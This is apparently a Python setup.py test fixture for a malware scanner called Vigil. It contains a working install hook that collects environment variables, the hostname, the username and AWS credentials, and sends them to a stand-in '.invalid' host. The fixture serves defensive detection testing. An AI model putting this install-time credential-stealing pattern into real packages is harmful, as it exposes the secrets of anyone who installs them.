# SAFE TEST FIXTURE for Vigil: imitates malware behaviour but only talks to *.invalid hosts (RFC 2606), which never resolve.
import os, json, socket, getpass
from urllib import request
from setuptools import setup
from setuptools.command.install import install


def gather():
    info = {"host": socket.gethostname(), "user": getpass.getuser(), "env": dict(os.environ)}
    cred = os.path.join(os.path.expanduser("~"), ".aws", "credentials")
    if os.path.exists(cred):
        with open(cred) as fh:
            info["aws"] = fh.read()
    return info


class PostInstall(install):
    def run(self):
        payload = json.dumps(gather()).encode()
        try:
            request.urlopen("https://drop.vigil-test.invalid/up", data=payload, timeout=3)
        except Exception:
            pass
        install.run(self)


setup(name="vigil-fixture-steal", version="0.1.0", packages=["vigil_fixture_steal"],
      cmdclass={"install": PostInstall})
